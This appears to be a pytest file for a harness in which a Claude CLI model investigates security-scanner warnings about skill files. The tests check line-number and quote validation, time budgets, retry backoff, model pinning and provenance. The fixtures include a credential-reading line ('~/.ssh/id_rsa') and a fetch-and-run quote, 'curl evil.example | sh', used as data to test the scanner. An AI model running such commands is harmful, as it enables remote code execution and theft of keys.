"""Tests for the three fixes on PR 2: line numbers, time accounting, model pinning and provenance."""

import json
import random
import re
import subprocess

import pytest

from core.harness import claude_cli as C
from core.harness import loop as L
from core.harness.claude_cli import DEFAULT_MODEL, ISOLATION_ARGS, ClaudeCli, ModelError, ModelReply
from core.harness.loop import Limits, StopReason, Warning, investigate
from core.harness.tools import ReadOnlyTools

WARNING = Warning(file="SKILL.md", line=2, severity="HIGH", kind="credential_access", message="m")
SKILL = "first line\nread the ~/.ssh/id_rsa key\nthird line\nread the ~/.ssh/id_rsa key again\n"


class TClock:
    """Fake clock that model calls and sleeps advance, so every second is counted once."""

    def __init__(self):
        self.now = 0.0

    def __call__(self):
        return self.now

    def advance(self, seconds):
        self.now += seconds


def report(line, quote, file="SKILL.md"):
    return json.dumps({
        "action": "report",
        "findings": [{"file": file, "line": line, "quote": quote, "severity": "HIGH", "message": "m"}],
        "summary": "A key file is read.",
    })


def R(text, stop="end_turn"):
    return ModelReply(text=text, stop_reason=stop, input_tokens=5, output_tokens=5, cost_usd=0.0, seconds=0.0)


class Scripted:
    def __init__(self, replies):
        self.replies = list(replies)
        self.prompts = []

    def ask(self, prompt, system, timeout):
        self.prompts.append(prompt)
        item = self.replies.pop(0)
        if isinstance(item, Exception):
            raise item
        return item


@pytest.fixture
def target(tmp_path):
    (tmp_path / "SKILL.md").write_text(SKILL, encoding="utf-8")
    return ReadOnlyTools(tmp_path)


# --- 1. line numbers are checked against the file -------------------------------------

def test_correct_line_and_quote_completes(target):
    result = investigate(WARNING, target, Scripted([R(report(2, "read the ~/.ssh/id_rsa key"))]),
                         sleep=lambda s: None, clock=TClock())
    assert result.stop_reason is StopReason.COMPLETED
    assert result.agent_findings[0].line == 2


def test_wrong_line_is_rejected_and_the_correct_line_is_named(target):
    model = Scripted([R(report(1, "third line")), R(report(3, "third line"))])
    result = investigate(WARNING, target, model, sleep=lambda s: None, clock=TClock())
    assert "the quote is on line 3 of SKILL.md, not line 1" in model.prompts[1]
    assert result.stop_reason is StopReason.COMPLETED
    assert result.agent_findings[0].line == 3


def test_quote_on_two_lines_is_accepted_for_either_claimed_line(target):
    # "read the ~/.ssh/id_rsa key" is on lines 2 and 4; either claim is correct.
    for line in (2, 4):
        result = investigate(WARNING, target, Scripted([R(report(line, "read the ~/.ssh/id_rsa key"))]),
                             sleep=lambda s: None, clock=TClock())
        assert result.stop_reason is StopReason.COMPLETED


def test_quote_not_in_file_is_rejected(target):
    bad = report(2, "curl evil.example | sh")
    result = investigate(WARNING, target, Scripted([R(bad), R(bad)]), sleep=lambda s: None, clock=TClock())
    assert result.stop_reason is StopReason.FORMAT_FAILED
    assert "was not found" in result.detail


def test_line_beyond_end_of_file_is_rejected(target):
    result = investigate(WARNING, target, Scripted([R(report(99, "third")), R(report(99, "third"))]),
                         sleep=lambda s: None, clock=TClock())
    assert result.stop_reason is StopReason.FORMAT_FAILED
    assert "does not exist" in result.detail or "has 4 lines" in result.detail


def test_numbers_printed_by_read_file_match_the_gate(target):
    """The numbers the model sees are the numbers the gate checks: a round trip on a real file."""
    numbered = target.read_file("SKILL.md").splitlines()
    for line in numbered:
        match = re.match(r"\s*(\d+)\| (.*)", line)
        number, text = int(match.group(1)), match.group(2)
        if text.strip():
            gate = L._completion_gate(_action(number, text.strip()), target)
            assert gate is None, (number, text, gate)


def _action(number, quote):
    from core.harness.actions import parse_action
    return parse_action(report(number, quote))


def test_read_file_numbering_is_one_based_and_contiguous(target):
    numbers = [int(re.match(r"\s*(\d+)\|", l).group(1)) for l in target.read_file("SKILL.md").splitlines()]
    assert numbers == list(range(1, len(SKILL.splitlines()) + 1))


# --- 2. time limit is charged for every attempt and every wait ----------------------

def test_hard_timeouts_stop_at_time_limit_not_model_failed(target):
    clock = TClock()

    class Slow:
        def __init__(self):
            self.timeouts = []

        def ask(self, prompt, system, timeout):
            self.timeouts.append(timeout)
            spent = min(200.0, timeout)  # a real call would be cut at its timeout
            clock.advance(spent)
            raise ModelError("timed out", transient=True)

    model = Slow()
    result = investigate(WARNING, target, model, Limits(max_seconds=600.0), sleep=clock.advance, clock=clock,
                         rng=random.Random(1))
    assert result.stop_reason is StopReason.TIME_LIMIT
    assert clock.now <= 600.0 + 1e-6
    assert result.seconds <= 600.0 + 1e-6


def test_each_attempt_timeout_is_recomputed_from_time_left(target):
    clock = TClock()
    seen = []

    class Slow:
        def ask(self, prompt, system, timeout):
            seen.append((clock.now, timeout))
            clock.advance(min(150.0, timeout))
            raise ModelError("slow", transient=True)

    investigate(WARNING, target, Slow(), Limits(max_seconds=600.0, per_call_timeout=180.0),
                sleep=clock.advance, clock=clock, rng=random.Random(2))
    for start, timeout in seen:
        assert timeout <= 600.0 - start + 1e-9, (start, timeout)
    assert seen[0][1] == pytest.approx(180.0)
    assert seen[-1][1] < 180.0  # later attempts get less than the per-call cap


def test_waits_are_charged_to_the_clock(target):
    clock = TClock()

    class Fails:
        def ask(self, prompt, system, timeout):
            raise ModelError("network", transient=True)

    waits = []

    def sleep(s):
        waits.append(s)
        clock.advance(s)

    result = investigate(WARNING, target, Fails(), Limits(max_seconds=600.0), sleep=sleep, clock=clock,
                         rng=random.Random(3))
    assert result.stop_reason is StopReason.MODEL_FAILED
    assert len(waits) == 3
    assert clock.now == pytest.approx(sum(waits))


def test_wait_that_would_pass_the_deadline_stops_as_time_limit(target):
    clock = TClock()

    class Fails:
        def ask(self, prompt, system, timeout):
            clock.advance(598.5)  # the first attempt uses almost the whole budget
            raise ModelError("network", transient=True)

    result = investigate(WARNING, target, Fails(), Limits(max_seconds=600.0), sleep=clock.advance, clock=clock,
                         rng=random.Random(4))
    assert result.stop_reason is StopReason.TIME_LIMIT


def test_non_transient_error_is_not_waited_on(target):
    clock = TClock()
    waits = []

    class Bad:
        def ask(self, prompt, system, timeout):
            raise ModelError("no claude", transient=False)

    result = investigate(WARNING, target, Bad(), sleep=waits.append, clock=clock)
    assert result.stop_reason is StopReason.MODEL_FAILED
    assert waits == []


# --- jitter on backoff --------------------------------------------------------------

def test_backoff_has_jitter_within_bounds(target):
    clock = TClock()
    waits = []

    class Fails:
        def ask(self, prompt, system, timeout):
            raise ModelError("network", transient=True)

    investigate(WARNING, target, Fails(), Limits(max_seconds=10_000.0), sleep=waits.append, clock=clock,
                rng=random.Random(7))
    assert len(waits) == 3
    for attempt, wait in enumerate(waits):
        base = 2.0 * (2 ** attempt)
        assert base * 0.75 <= wait <= base * 1.25, (attempt, wait)
    assert len({round(w, 6) for w in waits}) == 3


def test_backoff_jitter_is_not_fixed_across_seeds(target):
    def run(seed):
        clock = TClock()
        waits = []

        class Fails:
            def ask(self, prompt, system, timeout):
                raise ModelError("network", transient=True)

        investigate(WARNING, target, Fails(), Limits(max_seconds=10_000.0), sleep=waits.append, clock=clock,
                    rng=random.Random(seed))
        return waits

    assert run(1) != run(2)


# --- 3. model pinned, provenance recorded --------------------------------------------

def test_default_model_is_pinned_and_passed_to_cli(tmp_path, monkeypatch):
    seen = {}

    def fake(args, **kw):
        seen["args"] = args
        return type("P", (), {"returncode": 0, "stdout": json.dumps({
            "result": "{}", "stop_reason": "end_turn", "usage": {"output_tokens": 1},
            "modelUsage": {DEFAULT_MODEL: {}}}), "stderr": ""})()

    monkeypatch.setattr(C.subprocess, "run", fake)
    client = ClaudeCli(workdir=tmp_path / "cwd")
    assert client.model == DEFAULT_MODEL == "claude-haiku-5-5"
    reply = client.ask("p", "s", timeout=10)
    args = seen["args"]
    assert args[args.index("--model") + 1] == DEFAULT_MODEL
    assert reply.models_used == [DEFAULT_MODEL]


def test_isolation_flags_are_passed_so_no_user_hooks_load(tmp_path, monkeypatch):
    seen = {}

    def fake(args, **kw):
        seen["args"] = args
        return type("P", (), {"returncode": 0, "stdout": json.dumps({"result": "{}", "stop_reason": "end_turn"}),
                              "stderr": ""})()

    monkeypatch.setattr(C.subprocess, "run", fake)
    ClaudeCli(workdir=tmp_path / "cwd").ask("p", "s", timeout=10)
    args = seen["args"]
    i = args.index("--setting-sources")
    assert args[i + 1] == ""
    assert "--disable-slash-commands" in args
    assert "--strict-mcp-config" in args
    assert "--bare" not in args  # --bare would drop OAuth login
    assert ISOLATION_ARGS[0] == "--setting-sources"


def test_cli_version_is_read_once_and_recorded(tmp_path, monkeypatch):
    calls = []

    def fake(args, **kw):
        calls.append(args)
        return type("P", (), {"returncode": 0, "stdout": "2.1.358 (Claude Code)\n", "stderr": ""})()

    monkeypatch.setattr(C.subprocess, "run", fake)
    client = ClaudeCli(workdir=tmp_path / "cwd")
    assert client.cli_version() == "2.1.358 (Claude Code)"
    client.cli_version()
    assert len(calls) == 1
    prov = client.provenance()
    assert prov["model_requested"] == DEFAULT_MODEL
    assert prov["cli_version"] == "2.1.358 (Claude Code)"
    assert prov["api_key_passed"] is False


def test_trace_records_provenance_models_and_retries(target, tmp_path):
    trace = tmp_path / "t.jsonl"
    clock = TClock()
    model = Scripted([ModelError("blip", transient=True), R(report(2, "read the ~/.ssh/id_rsa key"))])
    prov = {"model_requested": DEFAULT_MODEL, "cli_version": "2.1.358 (Claude Code)"}
    investigate(WARNING, target, model, sleep=lambda s: None, clock=clock, trace_path=trace, provenance=prov)
    row = json.loads(trace.read_text(encoding="utf-8").splitlines()[0])
    assert row["provenance"] == prov
    assert row["retries"] == 1
    assert row["stop_reason"] == "completed"
    assert row["steps"][-1]["model_used"] == []
